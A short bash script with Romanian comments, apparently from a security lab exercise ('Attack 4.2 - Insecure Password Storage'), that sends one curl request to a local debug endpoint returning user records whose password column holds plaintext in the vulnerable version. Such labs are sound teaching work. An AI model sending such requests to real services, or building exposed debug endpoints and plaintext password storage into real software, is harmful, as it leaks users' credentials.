#!/bin/bash

# Atac 4.2 - Insecure Password Storage
# Apelam endpoint-ul de debug care returneaza utilizatorii.
# In versiunea vulnerabila, coloana password_hash contine parole in clar.

BASE_URL="http://127.0.0.1:5000"

echo "[*] Attack 4.2 - Insecure Password Storage"

curl -i -s "$BASE_URL/api/debug/users"

echo
